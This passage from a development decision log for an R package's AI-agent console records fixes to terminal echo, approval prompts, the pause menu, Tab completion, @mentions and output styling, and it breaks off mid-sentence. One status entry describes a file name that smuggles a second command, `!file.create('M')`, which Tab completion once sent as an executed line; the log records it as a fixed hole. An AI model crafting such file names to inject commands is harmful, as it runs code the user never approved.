- Final visual loop, round 1 (2026-10-24): Tasks 48 and 50: where readline reads the tty
  (`console_readline_tty()`, now in L0 with `tty_question()`), a console question switches to the
  saved modes with `-echo`, and `gptr_readline()` turns the echo on as readline starts, its prompt
  opening with `\r\033[K`: a key typed while the question's rows were written was echoed by the
  terminal before the chevron and then again by readline (` l    ↳ draft kept ...` and
  `›  loess fit`, once under a stall); with the echo off as it started, readline showed no answer
  (Task 48's own visual check). A D console without readline keeps the echo. Contract-visible: 04
  section 5 `tty_question()` row. Tests: test-console-typing.R "a terminal call's question reads in
  the saved modes from before its rows (review)", "a question during a terminal call reads with the
  saved modes, then the call's".
- Final visual loop, round 1 (2026-10-24): Task 49: an approval's flag has one shape in the ask and
  in `?`, `[<level> <category>] <call>` (`ui_flags()`), its backticked names inline code and an
  object's `<class,
  size>` written `(class, size)` as the mention line writes it; the `?` view's first row names no
  level where the reason row does. The ask showed literal backticks and angle brackets, `?` wrote
  `[2] file_write  <call>` and named the level twice. Contract-visible: 04 section 15.4 IC-53
  item 8. Tests: test-console-ui.R "a flag has one shape in the ask and in ?, in the console's words
  (visual round 1)".
- Final visual loop, round 1 (2026-10-24): Task 51: a `gptr_wait()` in the console's `!` code makes
  the sessions it waits for the console's foreground while it lasts (`console_wait()`,
  `console_state()$waited`), outside the code's evaluation (`.gptr_eval_outside`: its sink lifted,
  the options from before it) and with the keys read as during a prompt's call (`console_reading()`,
  which `console_send()` uses too), so a run sent to the background with [b] shows its rows, live
  row and status line and Enter steers it. [b]'s row says what holds at the chat prompt, where
  nothing runs it: `in the background · !!gptr::gptr_wait(gptr::gptr_last())
  continues it here`. Before, the row said `running in the background · gptr_wait() brings it back`,
  the session did not move for 25 s, and the wait ran it to its end with nothing on screen while a
  typed line was echoed raw. Contract-visible: 04 sections 7 `gptr_wait()`, 15.10 (the pause menu).
  Tests: test-console-repl.R "a terminal: a run sent to the background shows again while the console
  waits for it".
- Final visual loop, round 2 (2026-10-24): Task 54: a console question passes its answers to its
  read (`accept(line)`: an approval's keys and `n <text>`, a choice's numbers); the drain after its
  rows returns the first whole line `accept` takes (`typed_answer()`), echoed after the chevron, and
  once the drain read fd 0 `readline_answer()` takes one however soon it is read (outside a run
  nothing was drained, so a line typed before the question still never answers it). `accept` is a
  predicate for the pause menu too. `y` typed 20 ms after `Allow r?` (250 ms in TERM=dumb) became a
  steer and the question was asked again. Contract-visible: 04 sections 5 `readline_answer()`, 15.10
  IC-76. Tests: test-console-typing.R "a terminal: an answer typed as a question shows answers it, T
  and D (visual round 2)".
- Final visual loop, round 2 (2026-10-24): Task 55: `console_wait()` writes in the console's colours
  (`cli.num_colors = console_colors()`, as the live row and `console_keep()` do): the evaluation's
  writer puts its capture back after the first row, and below 256 colours the delivered steer had no
  band and the status line was SGR 2, fainter than the grey before the wait. Contract-visible: 04
  section 15.10 (the pause menu's [b]). Tests: test-console-repl.R "a terminal: a run sent to the
  background shows again while the console waits for it".
- Final visual loop, round 2 (2026-10-24): Task 56: while `console_wait()` waits the REPL counts as
  sending (`rs$sending`), so `console_repl_prompt()` finds its reader: the live row shows the draft
  and the queue view, `console_queued()` counts the held lines, and a follow-up waits for the next
  prompt, as in a prompt's call. The row stayed `thinking 11s · ctrl-c pause` while keys were read,
  so a steer was typed blind. Contract-visible: 04 section 15.10 (the pause menu's [b]). Tests:
  test-console-repl.R "a terminal: a run sent to the background shows again while the console waits
  for it".
- Final visual loop, round 2 (2026-10-24): Task 58: a D console's call sets `-echo noflsh`, so
  SIGINT leaves a line being typed in the terminal, and the pause menu drains fd 0 after its rows as
  a question does (`ui_drain()`, shared with `ui_console_read()`): the partial line is kept in the
  history above the chevron and a whole line that is a key answers. TERM=dumb lost the line at
  Ctrl-C (the kernel flushed it), and without the drain the menu read it as `and colour by gearc`.
  Contract-visible: 04 sections 5 `tty_call()`, 15.10 IC-76. Tests: test-console-typing.R
  "TERM=dumb: a line being typed at Ctrl-C is kept, never the menu's (visual round 2)".
- Final visual loop, round 3 (2026-10-24): Task 71: every question's row for an answer that is no
  answer is in the console's lower-case terms (`ui_reask()`, dim at column 4, rows of whole terms,
  the keys bold): `not a key ·
  kept in history ↑ · s, f, c, a or b`,
  `not an answer · kept in history ↑ · y, a, p, n, n <instead> or ?`, `not
  an answer · a number`, `a pasted block is not an answer`,
  `no valid answer after 5 tries · refused`; `a and p
  are not offered: <why>` and an IDE console's draft row lose their capitals and full stops. The
  pause menu and the approval wrote `Not a key: '<text>' (kept in history).` and
  `Paused. Type s, f, c, a or b.`, two sentences that repeated the bold title right above them.
  Contract-visible: 04 section 15.10 IC-75, IC-77 item 3, the pause menu. Tests: test-console-ui.R
  "invalid answers are explained and kept; five end in a refusal the model is told", "every question
  asks again in one style: dim rows at column 4 (review)"; test-console-interrupt.R (the pause
  menu's keys).
- Final visual loop, round 3 (2026-10-24): Task 80: a D console's question waits for typing to pause
  as a T console's does (Task 19): before its rows `console_ask_wait_lines()` reads fd 0 in the
  drain's mode until no key has come for `ask_ready()`'s interval, routes a line ended meanwhile as
  typed during the run, and holds the partial line in the reader (`rd$part`, `typed_join()`) for the
  drain after the rows, which keeps it; the drain's mode turns the terminal's editing off, so DEL,
  Ctrl-H, Ctrl-W and Ctrl-U act as it would (`tty_line_edit()`, Task 83: a Ctrl-U typed in the wait
  was kept as `<U+0015>`). In TERM=dumb an approval that came while
  `please make the plot simple, use a log scale` was typed kept `please
  make the plot s` and took `imple, use a log scale` as an invalid answer. Contract-visible: 04
  section 15.10 IC-76 (a question waits for typing to pause). Tests: test-console-typing.R "a D
  console's question waits for typing to pause; a line finished then steers", "a question drains fd
  0 before it reads: lines steer, a partial line is kept", "lines read in the drain's mode get the
  terminal's edits (Task 80's visual check)".
- Final visual loop, round 3 (2026-10-24): Task 81: the pause menu's title is `? Paused` always:
  with a sub-agent running it was `? Paused sdc8df9bda4`, a session id shown nowhere else; [s] and
  [f] act on the console's own session, which the live row and the sub-agent rows name.
  Contract-visible: 04 section 15.10 (the pause menu). Tests: test-console-interrupt.R (the menu's
  title).
- S9 in RStudio (2026-10-25): Task 92: the console REPL shows a gptr warning signalled while it
  reads a prompt or runs a line at once, `Warning: <text>` escaped, through the console's writer
  (the live row cleared and redrawn), and muffles it; `warn >= 2` and `warn < 0` keep R's semantics.
  Only the readline-limit warning had that: any other waited for `/exit` (warn = 0) or was boxed by
  RStudio beside a stale live row (warn = 1), as Task 39's messages were. Contract-visible: 04
  section 2. Tests: test-console-message-stream.R "a gptr warning during a run is a console notice,
  never an IDE's box (S9)".
- Amended by D-253 (R19): the [b] row's `gptr_wait()` call has `!!` only while a console REPL is on
  the stack.
- Amended by D-263 (FIX-28): a T console's call turns bracketed paste on, which the steering
  review's paste item rejected; the markers decide a paste and the timing rule only batches without
  them.

## D-244 - P28 trigger-only completion and special tokens (2026-10-21)
- Rule (P28 Tasks 22-24): completion only after `@`, `!`, `!!`, `/` and `peter$` or `@obj$` members,
  never on natural language; `!`, `/` and `@` show what they do. Amends D-183.
- Task 22: in terminal R (R's own Unix readline on a tty, `R_COMPLETION` not FALSE) Tab completes
  only after the trigger characters. `console_complete(line, end)` (new `console-complete.R`) gives
  full words: R's own completion of the code on a `!` line, objects then files and directories after
  `@`, members after `@obj$` and `peter$`, commands and `/skill:<name>` for a first word starting
  with `/`, else nothing. The REPL's reader installs `console_completer()` as `custom.completer`
  around its `peter>` and `... ` reads only, so questions, the pause menu and tool `readline()`
  calls keep R's completion, and `+ ` (continuing `!` code) keeps R's own; a caller's completer is
  kept and completes the `!` lines. The composer's Tab calls the same completer: during a run
  several candidates replace the live row's status words until the next key, without widening the
  padded status (the draft moves only while they show), and at the idle editor they are listed on a
  dim row at column 2 above the prompt's row, as readline lists them at its prompt.
  `console_object_visible()` became `console_objects()`, which @mentions and the completer share.
  Visible now: `summarise the da` + Tab stays as typed (R completed `da` to `dat`); `@mtc` completes
  `@mtcars_copy`; `/re` + Tab-Tab lists `/redo /resume /retry /review /rewind`, not R's
  `/read.csv ... /rep`. The plan installed the completer around every continuation read; `+ ` is
  left out, since the line there is R code. Contract-visible: 04 section 15.10 IC-81, IC-76; 03
  sections 3.2 and 6.17. Tests: test-console-completion.R "completion comes only after @, !, !!, /
  and peter$, in full words (IC-81)", "R's completion through the adapter gives the table's words as
  its token's (IC-81)", "the adapter sets fileName first, so a failure completes nothing (IC-81)",
  "a caller-owned completer completes ! lines; the triggers stay gptr's (IC-81)", "the reader
  completes around its prompt reads, not at + and not unflagged (IC-81)", "a terminal: Tab completes
  after @, / and ! and never natural language (IC-81)"; test-console-typing.R "Tab completes a
  trigger word; several show on the live row until a key (IC-81)"; test-console-input.R "a draft at
  the prompt completes a trigger word; several are listed above (IC-81)", "the draft keeps its
  column as the status changes; the status only widens (review)". Status 2026-10-27 (FIX-34
  review round 4): `console_complete()` returns no word holding a control character, whatever its
  source, so a file named `bang\n!file.create('M')` is not offered; formerly Tab and Enter on
  `@ban` sent `!file.create('M')` as a `!` line, which ran. 04 section 15.10 IC-81 says so; test:
  test-console-completion.R "no completion holds a line end or another control character (review
  round 4)". Status 2026-10-27 (round 4 verification): `console_completer()` sets `fileName`
  FALSE again after `console_complete()`, so a string on a `!` line never goes to readline's own
  file-name completion, which no filter reaches; under `rc.settings(quotes = FALSE)` it completes
  nothing at the prompt, as the composer's Tab gave, where readline formerly offered every name.
  Test: test-console-completion.R "a ! line's string never goes to readline's file completion
  (round 4 verification)".
- Task 23: RStudio's console and Windows' Rgui and Rterm complete only after the trigger characters
  too. `console_completes()` decides where: R's own Unix readline on a tty, RStudio's console,
  Windows' Rgui and Rterm (utils' `.win32consoleCompletion()` calls the custom completer); not
  Positron's console, radian or R.app. RStudio sends its editor's requests through the same handler
  while `peter>` waits; its frame binds `isConsole`, and from the editor (FALSE) the adapter gives
  R's own completion. From the console it gives only the candidates that are syntactic names, and
  the token itself for none. The plan said an empty result shows no popup, but RStudio 2026.09 then
  shows its own completions (`.rs.getCustomRCompletions()` fails on an empty result:
  `subscript out of bounds`), and it inserts a candidate that is not a syntactic name in backticks
  (`use @fu` + Tab gave ``use `@fuel` ``), so @ words, `peter$` members, `/skill:` names and `x$y`
  complete nothing there. Visible now: in RStudio's console `summarise the da` + Tab and the
  automatic popup show nothing (were `data`, `date`, ...), `/mo` lists `mode model`, `!summ`
  completes `!summary`, `@fu` shows nothing (was RStudio's `(No matches)`). gptr writes no RStudio
  preference; `?peter` names `insert_matching` and `console_code_completion`. Contract-visible: 04
  section 15.10 IC-81, 03 section 6.17, `?peter`. Tests: test-console-completion.R "Windows' console
  completion completes only the triggers (IC-81)", "RStudio's console completes only the triggers;
  its editor gets R's (IC-81)", "unsupported input modes and IDE consoles keep completion options
  unchanged" (rewritten: IDE consoles get the scoped completer).
- Task 24: `!`, `/` and `@` show what they do. On a T console's live row a draft starting with `/`
  or `!` (a follow-up whatever the key) follows the hint `runs after this answer`, and a leading `!`
  takes the chevron's place, bold red
  (`▌ thinking 6s   runs after this answer   ! summary(fuel$mpg)`), as Codex's shell mode; the hint
  shows where it fits beside the status at its widest this run, so it neither widens the padded
  status nor comes and goes with the status words. At the prompt's editor the `!` after the prompt
  is bold red, with no hint, as nothing runs (the plan named the idle composer for both). After a
  prompt is sent, in every class, one dim line under it names what its mentions resolved to
  (`repl_mentions()`'s `said`):
  `@ fuel (data.frame, 32 x 4) · @ notes.md (6 lines) · @fit2 not found, sent as text`,
  `(first 40 lines)` or `(binary, 3 bytes)` for a file, `is a folder` for a directory, none without
  a mention. It wraps between its terms where it does not fit (the plan said one line; its own
  example is 99 columns, and a cut at 80 hid `not
  found`). A mention is now a word starting with `@`, as for completion: `x@tbl` attached `tbl`, and
  an e-mail address would have been reported `not found`. Contract-visible: 04 section 15.10 IC-76
  and IC-82, 03 section 6.17. Tests: test-console-input.R "a leading ! takes the chevron's place; /
  and ! drafts say when they run (D-244)", "the draft keeps its column as the status changes; the
  status only widens (review)", "a draft a run left is edited at the prompt; Enter returns it as
  readline would"; test-console-repl.R "@mentions: files become <file> blocks, bound names become
  objects", "a binary @file is announced, not inlined", "a long @file is marked truncated even when
  the first cut line is blank", "one dim line under a sent prompt names what its @mentions resolved
  to (D-244)"; test-console-typing.R "Tab completes a trigger word; several show on the live row
  until a key (IC-81)".
- Task 26 (its visual check): Positron's console gets no completer. Its ark has a tty stdin, so
  `console_completes()` took it for R's own readline on a tty, and the new banner offered
  `tab completes after @ ! /` there, where Positron's own completion never calls gptr's;
  `console_completes()` now asks `front_end()` first. Contract-visible: none (04 section 15.10 IC-81
  already excludes Positron). Tests: test-console-completion.R "unsupported input modes and IDE
  consoles keep completion options unchanged" (a Positron with a tty stdin).
- Review fixes of Tasks 22-27 (2026-10-23):
  - RStudio's console has the completer for the REPL's whole life (`repl_main()`, the caller's kept
    as the reader's `caller` for `+ `): RStudio also asks while a run works, in the evaluation's
    frames, so its popup opened on natural language typed for the next prompt and Enter or Tab took
    it (`then save the plot as
    plot_png()`). Contract-visible: 04 section 15.10 IC-81. Tests: test-console-completion.R
    "RStudio's console has the triggers for the REPL's whole life, a run's too (IC-81)", "the reader
    completes around its prompt reads, not at + and not unflagged (IC-81)".
  - The mention line writes every term as `@ <name> ...`: `@ fit2 not found, sent as text` and
    `@ data is a
    folder, sent as text`, beside `@ fuel (data.frame, 32 x 4)`; a missing name was echoed as typed,
    `@fit2`. Contract-visible: 03 section 6.17. Tests: test-console-repl.R "@mentions: files become
    <file> blocks, bound names become objects", "a binary @file is announced, not inlined".
- Live dogfood fixes (Task 28, 2026-10-23): Task 30: `/skill:` completes each skill `gptr_skills()`
  lists (as `/skills` lists them) besides the registered ones. The registry holds skills only once a
  session has started, so before the first prompt `/skill:` completed nothing. Contract-visible: 04
  section 15.10 IC-81. Tests: test-console-completion.R "/skill: completes the project's skills
  before the first prompt (Task 30)".
- Final visual loop, round 3 (2026-10-24): Task 77: R's Unix readline gets one completion from the
  console's completer, the candidates' common head (`console_completer(prev, prompt)`), so it never
  lists; where the head adds nothing the candidates are one dim row at column 2, as the composer
  lists them, written with the prompt and the line again (`completion_list()`), and readline gets
  none. A bare `/` completes the commands and `/skill:` once, skill names only after `/skill:`.
  Readline's list was printed in the input band (Terminal.app then filled every scrolled row with
  it) and the 48 words of `/` stopped at `--More--`, which took the next keys (`/me about summ`).
  Contract-visible: 04 section 15.10 IC-81. Tests: test-console-completion.R "completion comes only
  after @, !, !!, / and peter$, in full words (IC-81)", "R's readline gets one completion; several
  adding nothing are listed (visual round 3)", "a terminal: Tab completes after @, / and ! and never
  natural language (IC-81)".
- S9 in RStudio (2026-10-25): Task 90: for RStudio's editor (`isConsole` FALSE) the console's
  completer fails unless the caller owns one, so RStudio's own engine answers, as without peter. R's
  completion, which it gave there, inserted whole words in backticks (`` `fuel$mpg` ``,
  `` `stats::sd` ``) and replaced the engine's labels, `()` and argument tips. Contract-visible: 03
  section 6.17, 04 section 15.10 IC-81. Tests: test-console-completion.R "RStudio's console
  completes only the triggers; its editor gets RStudio's own (IC-81)".
- S9 in RStudio (2026-10-25): Task 91: where RStudio's console gets no candidate and the token holds
  a character other than letters, digits, `.` and `_`, the console's completer fails, so RStudio's
  own completion answers, as without peter. The token itself, which it gave, came back in backticks
  over the text on Tab (``the ratio is
  `3:` ``, ``/`skill:` ``, ``see `stats::` ``). A reserved word still gets the token: under
  `make.names()` `write a
  function` went to RStudio's engine, whose popup took Enter. Contract-visible: 03 section 6.17, 04
  section 15.10 IC-81. Tests: test-console-completion.R "RStudio's console completes only the
  triggers; its editor gets RStudio's own (IC-81)".
- Status 2026-10-28 (FIX-34 review round 5): an unquoted @mention's name is letters, marks and
  digits of any script with `_ . / ~ -`, not ending in a dot (it was ASCII letters and digits),
  so a non-ASCII name Tab completes since round 4 reads whole, as it does typed; formerly
  `@acc/café.csv` read `@acc/caf`, not found. In a non-UTF-8 Unix locale the name reaches the file
  system as unmarked UTF-8, so under C such a name is found, quoted or not (it never was). Tab
  still writes no quotes. Contract-visible: the console vignette (03 section 6.17 and 04 section
  15.10 name no character set). Tests: test-console-repl.R "an @name holds letters, marks and
  digits of any script, in C too (review round 5)"; test-console-completion.R "the @ name Tab
  completes is read whole, so its file is attached (review round 5)".
- Status 2026-10-28 (review round 5, the merge): an unquoted @mention's name that no file or
  object has is read as its leading run of ASCII letters, digits and `_ . / ~ -`, not ending in a
  dot (the name read before round 5), when a file or object has that, as text in a script written
  without spaces runs on after a name: `@df` and then Chinese with no space attaches `df` again,
  and `@x²` the object `x`. Otherwise the whole name is reported, a folder or not found; a quoted
  name is read whole. Contract-visible: the console vignette. Tests: test-console-repl.R "an @name
  nothing has is read as its leading ASCII run (round 5 merge)". Evidence: progress/fixes.md
  FIX-34's merge.
- Status 2026-10-28 (review round 5, the final merge): `fs_path()`, which hands the mention's
  candidate paths to the file system as unmarked UTF-8 in a non-UTF-8 Unix locale, is in
  `utils-encoding.R` (L0), beside `os_bytes()`, not P10's `tool-walk.R`, an L4 service the console
  (L5) may not call: from round 5 `repl_mentions()` called it there, which the layering test
  refused. Contract-visible: 03 section 3.2 (the file's row). Tests: test-arch-layers.R. Evidence:
  progress/fixes.md FIX-34's final merge.

## D-245 - P28 the console output vocabulary (2026-10-21)
- Rule (P28 Tasks 8-11, 25, 26): glyphs from the logo's cursor shapes, the logo palette, the input
  band, three tool kinds, R-only highlighting, whole transcript rows and a status line with the
  model and the context left. Amends D-186, D-187 and D-206.
- Task 8: one style table, `console_style()`, replaces `console_symbols()`. It holds the logo's
  cursor glyphs (`›` the person, `▎` a tool call, `▌` the agent, `↳` a queued message, `↑` the Up
  key, the bullets, ` · ` and `…`), ASCII where the output is not UTF-8 and in Windows consoles
  outside Windows Terminal and RStudio (U+258E and U+21B3 are not in WGL4); the logo red `#b85450`
  and the darker blue `#557ea8` at 256 colours or more, cli's red and blue below; dim; and the input
  band (`48;5;237` dark, `48;5;254` light) where 256 colours show it and `COLORFGBG` gives the
  background (`the$background`, read once). Visible now: a tool call starts with `▎` (ASCII `|`),
  not U+25CF (`*`); the waiting row shows a static `▌` (ASCII `#`), not Braille frames (`- \ | /`);
  the ASCII separator is ` - `, not ` | `, since `|` is now the ASCII strip. Contract-visible: 04
  section 15.10 IC-82, 03 sections 2.2 rule 5 and 6.17. Tests: test-console-render.R
  "console_style() holds the logo's cursor glyphs, ASCII where they may not show (D-245)",
  "console_style() gives the logo accents by depth and the band by background (D-245)", "the
  background comes from COLORFGBG's last field, read once (D-245)", "NO_COLOR keeps the glyphs and
  drops every SGR (D-245)", "no U+25CF dot and no Braille spinner anywhere in R/ (D-245)".
- Task 9: R code is highlighted in the logo palette. The style table gains the R code theme
  (`code`): reserved words red; strings, numbers and constants blue; calls bold; comments dim;
  operators and brackets in ink. `console_code()` highlights R in answer fences and tool calls above
  1 colour with `cli::code_highlight(code, getOption("cli.code_theme") %||% console_style()$code)`,
  so a user's theme wins. `code_light()`, the Solarized highlighter of other languages and of R
  lines that do not parse, is deleted; those are shown as written. Visible now: at 256 colours
  `function` is `38;5;167` and strings `38;5;67`, not cli's default theme (Solarized Dark in a
  terminal, the editor theme in RStudio); operators and brackets are no longer coloured; python,
  json and other fences show their body in ink between dim fences. The plan named a separate
  `gptr_code_theme()`; cli takes a theme as colour names, so it would have repeated the depth rule
  and the two hex values (plan amended). Contract-visible: 04 section 15.10 IC-82, 03 section 6.17.
  Tests: test-console-render.R "R code is highlighted in the logo palette and other code is plain
  (D-245)".
- Task 10: the transcript is written in whole rows. `render_markdown_stream()` holds the partial row
  and writes each row whole, at its line end or at its wrap (width - 4 in the margin), as Codex's
  newline-gated stream does; `reset_line()` and `finish()` end the held row, so other output still
  follows the text before it. A fenced line is written once, whole and highlighted, at its line end:
  the margin's streaming of a fenced line's characters and the `\r` redraw of one that fit a row are
  gone (amends D-187), and a fenced line broken by other output is written once, after that output,
  not half before it and whole after. One mode everywhere. Visible now: the waiting row stays until
  the answer's first whole row, not its first word or style, and an answer appears row by row. The
  claude-cli fixture of the #31 streaming test sends its three deltas as three rows.
  Contract-visible: 04 section 7.14, 03 section 6.17. Tests: test-console-render.R "the transcript
  is written in whole rows, each at its line end or its wrap (D-245)", "a row ended by other output
  is written then and continues at the margin, nesting kept", "a fenced line is written once, whole
  and highlighted, at its line end (D-245)", "a fenced line broken by other output is written once,
  after it (D-245)", "the spinner runs as a reactor task until the first rendered row (D-245)";
  test-console-wait.R "the first whole row ends the waiting row, not a style or a partial row
  (D-245)".
- Task 11: tool calls are cursor strips by kind. `console_tool_kind(name, spec)` gives `read` for a
  tool annotated read-only (`read_only`, which a trusted MCP server's `readOnlyHint` becomes),
  `agent` for Codex's collab call (`codex_agent`; gptr's own sub-agents are `peter()` calls in `r`),
  else `act`. A read is one dim line (`▎ read  R/plot.R`) with no result line unless it fails; an
  act has a red strip and its name bold, an MCP call shown as `server/tool` with its arguments dim;
  an agent call has the blue block. Result lines are dim, the elapsed time after the separator
  (`+ fit · 1.2 s`, `done · 3.0 s`, from a second as before, not ` (1.2 s)`), errors in the logo
  red, an edit's diff `+` blue and `-` red with its file headers dim (amends 6e7e859, where a
  successful removal was plain and `+++ b/` green). A sub-agent's lines read
  `▌ sub-agent a (haiku) started` and `▌ sub-agent a done (1/3) · 4 turns · 12 s`, the block blue
  (the model moves before `started`). They are drawn inside the agent's `r` evaluation, whose
  options say 1 colour, so the evaluation now holds the console's colours (`.gptr_console_colors`,
  read by `console_colors()`) beside its margin, and the line is styled in them. The plan named a
  CLI route's Read, Grep, Glob, LS, Bash, Edit and Write; none reaches the console (the claude CLI
  runs with `--tools ""` and calls gptr's own tools over MCP, whose annotations decide; Codex
  reports shells, file changes, web searches and MCP calls, all act, and its collab call), so the
  kinds read only the annotation and `codex_agent` (plan amended). Contract-visible: 04
  section 15.10 IC-82, 03 section 6.17. Tests: test-console-render.R "tool calls are cursor strips
  tinted by kind (D-245)"; test-console-message-stream.R "an edit's diff is red and blue while a
  failed edit says error: (D-245)".
- Review fixes of Tasks 8-15 (2026-10-21):
  - A line typed while an answer streams no longer cuts the answer. Its routing
    (`console_typed_route()`) paused the rendering, which wrote the held row as a short row, ended
    the Markdown block and, on resume, started a new waiting row at 0 s inside the answer. Nothing
    of the held row is on screen since Task 10, so the queue line now goes between whole rows and
    only the waiting row is cleared (keeping its clock); `reset_line()` is gone, so a notice or a
    question no longer ends the held row either: it continues after them. Contract-visible: 04
    sections 7.14 and 15.10 IC-82, 03 sections 6.8.3 and 6.17. Tests: test-console-typing.R "a line
    queued while an answer streams goes between its whole rows (D-245)"; test-console-render.R
    "other output goes between whole rows; the held row continues, nesting kept (D-245)", "the
    console UI prompts between whole rows; the held row waits (D-186, D-245)".
  - The console has one grey, the style table's `dim` (SGR 2): the status line, the CLI thinking
    line, the verbosity-3 request and `(thinking)` lines, the retry and compaction lines and the
    paste notice used cli's `col_grey()` (SGR 90), which most terminals draw differently from the
    dim results, read calls, fences and queue lines. The REPL's own echo of an interpolated prompt,
    `> how many rows: 32` (a hard-coded ASCII `>`), is deleted: the gateway's
    `Interpolated prompt: ...` notice already shows it at verbosity 2. Contract-visible: 04 Sections
    2.2 (the `interpolated` class), 15.10 IC-82, 03 section 4.1.4. Tests: test-console-render.R "the
    console's one grey is the style table's dim (D-245)" and the compaction and thinking-line cases;
    test-console-repl.R "an interpolated prompt is shown once, by the gateway's notice, at verbosity
    2".
  - Inline code in an answer takes the blue accent (`38;5;67` at 256 colours, `34` at 16, none at
    1), from the style table: it was cli's cyan (`36`), the one accent outside the logo palette left
    in the transcript. Contract-visible: 04 section 15.10 IC-82, 03 section 6.17. Tests:
    test-console-render.R "inline code in an answer takes the blue accent, not cli's cyan (D-245)".
  - Tool rows of consecutive requests group as those of one response. The waiting row between
    requests opened with a blank line after a tool block, so a run of read calls was grouped or
    spaced by whether the model sent them in one response, which the person cannot see.
    `console_gap()` now gives a waiting row after a tool block no blank and keeps the tool block
    open: another tool block follows it directly, any other block opens with the blank it owes,
    written on the cleared row (an LF after a cleared row, one blank as before). Contract-visible:
    04 section 15.10 IC-82, 03 section 6.17. Tests: test-console-render.R "a foreground run
    separates text, tool and status blocks once (D-186, D-245)".
  - An edit's diff leaves out its file headers (`--- a/`, `+++ b/`): the call line `▎ edit  notes.R`
    names the file, and the headers took 2 of the 12 rows; hunk headers stay dim. Contract-visible:
    04 section 15.10 IC-82, 03 section 6.17. Tests: test-console-render.R "tool calls are cursor
    strips tinted by kind (D-245)".
- Visual review fixes (2026-10-21; screenshots of 0ee69a0 in Terminal.app, tmux, VS Code, RStudio,
  Positron, R.app and the degraded modes):
  - The one grey is a colour where 256 colours show: `#878787`, halfway between the logo's ink and
    cream (cli's cell 244), else SGR 2. RStudio maps SGR 2 to `brightness(0.75)`, which leaves black
    text black, and Positron draws it in full ink, so the approval's key words, hints, fences, queue
    lines, read calls and the status line were as loud as the answer there. Link URLs, quote marks,
    rules, fence lines and R comments take the same grey. Contract-visible: 04 section 15.10 IC-82.
    Tests: test-console-render.R "console_style() gives the logo accents by depth and the band by
    background (D-245)" and the renderer's styling cases; the 256-colour cases of test-console-ui.R
    and test-console-typing.R.
  - A call's code sits under its name at column 4, with its result rows and the approval's keys, and
    its fence lines are gone: the strip at column 2, the name at 4, the fence and code at 2 and the
    results at 4 gave one block several left edges, the fence repeated the tool name (`▎ r`
    over ```` ```r ````), and the dim backticks read as stray marks. A one-line r call is
    highlighted as the same code in a block is. The `?` detail view and the approval's own call line
    follow (`console_code_rows()`, `console_lang()`). Answer fences stay Markdown (D-187).
    Contract-visible: 04 section 15.10 IC-77 and IC-82, 03 section 6.17. Tests:
    test-console-fences.R "tool code shows on the tool line when it fits, else under its name, never
    cut", "R code in a call block is highlighted at any length; other code is plain (D-245)";
    test-console-ui.R "the detail view shows at most 40 code rows at column 4, as the call block
    (D-187)".
  - Highlighted R has no help links: in RStudio `cli::code_highlight()` turned every call (`lm`,
    `plot`, `write.csv`, `c`) into a help hyperlink with a dotted underline, outside the palette and
    unlike every other console; `console_code()` sets `cli.hyperlink_help = FALSE` around it.
    Contract-visible: 04 section 15.10 IC-82. Tests: test-console-render.R "highlighted R has no
    help links, as RStudio would add (visual review)".
  - A diff row wider than the console is cut with `…`, never wrapped: the word wrap collapsed runs
    of spaces, so at 60 columns `+     xlab = "weight (1000 lb)", ylab = "miles per gallon")` showed
    as `+ xlab = ...` with `gallon")` on a row of its own, blue but without its `+`.
    Contract-visible: 04 section 15.10 IC-82, 03 section 6.17. Tests: test-console-render.R "a diff
    row wider than the console is cut, its spaces and sign kept (visual review)".
  - The person's ASCII chevron is doubled, `>>`: with `>` an answer (`> y`) and a delivered steer
    read as R's own prompt and an evaluated line. Continuation rows take its width
    (`console_person_rows()`). Contract-visible: 04 section 15.10 IC-76, IC-77 and IC-82, 03
    section 6.8.3. Tests: test-console-render.R "console_style() holds the logo's cursor glyphs,
    ASCII where they may not show (D-245)" and the ASCII prompt cases of test-console-ui.R,
    test-console-repl.R and test-console-typing.R.
  - An answer's prose wraps at 100 columns at most (`render_markdown_stream()`), however wide the
    console: in a maximised VS Code panel (131 columns) it ran to 127 characters a row, far wider
    than the code and tool blocks around it. Code rows are not wrapped by the stream, and a table
    wider than 100 columns prints verbatim as one too wide for the console does. Contract-visible:
    04 section 7.14, 03 section 6.17. Tests: test-console-render.R "prose wraps at 100 columns at
    most, however wide the console (visual review)".
  - In the console margin the renderer reads the Markdown at every colour depth: without colour
    (NO_COLOR, TERM=dumb, R.app) inline code kept its backticks, emphasis its stars, headings their
    `#` and bullets were `-` in a UTF-8 console, so paragraphs wrapped at other words and the text
    differed from every colour console, although only colour capability differs between them. Now
    only the SGR differs; the plain mode without colour (pipes, knitr, Rscript) keeps the markdown
    characters. Contract-visible: 04 section 15.10 IC-82, 03 section 6.17. Tests:
    test-console-render.R "a console shows the same text at any colour depth; only SGR differs
    (visual review)", "blank lines collapse and nested lists keep their indentation (D-186)".
  - Text gptr keeps in the history instead of sending is listed as the person's held text, dim at
    column 0 like a queue line, `↳ kept in history ↑ · and label the axes`
    (`↳ not kept (gptr.history is off) · ...`), cut to three rows:
    `[gptr] kept in history (↑): 'and label the axes'` was the one full-ink, bracketed line inside
    the tool block it was printed in, and read as part of the approval. Contract-visible: 04
    section 15.10 IC-76. Tests: test-console-typing.R "an abort sends nothing queued: it goes to the
    history, listed once (D-242)", "an abort's status line says aborted once; the kept list follows
    it, then a blank row" and the drain cases; test-console-interrupt.R "a steer typed in a tool and
    then aborted is kept in the history, never sent later".
  - A queue line never splits an answer: while the answer's text block is open it waits in the run's
    record and is written, as a block of the person's lines, when any other block starts (the
    waiting row, a tool call, the delivered message, the status line). Between whole rows it had
    still cut a sentence (`Heavier cars should` / `↳ steer · ...` / `use more fuel`) at a row that
    depended on when Enter was pressed, and written during the waiting row it stuck to the answer
    that followed. Task 18 moves it to the live row only in T class, so D and L consoles keep this.
    Contract-visible: 04 section 15.10 IC-82. Tests: test-console-typing.R "a line queued while an
    answer streams waits for its block to end (visual review)", "a queue line is a block of its own:
    a blank row before the text after it", "a terminal: typed text shows when queued and delivered,
    never in the answer (D-242)".
  - The pause menu stops only the waiting rows: `policy_menu()` called `console_render_pause()`,
    which ended the answer's held row as a short row, so the sentence was cut at the menu
    (`so part of this` / menu / `gap is the
    weight effect ...` as a new paragraph) at a word that depended on timing, the main difference
    between otherwise identical transcripts. The held row now continues after the menu, which goes
    between whole rows; an abort, and the menu's [b], still end the stream. Contract-visible: 04
    section 15.10 IC-82. Tests: test-console-interrupt.R "the pause menu leaves the answer's held
    row to continue after it (visual review)".
  - A cut answer is marked: an answer that ends aborted, failed or truncated (its `stop_reason`, at
    `message_end`, where `run_abort()` ends it), the pause menu's [b], `console_render_pause()` and
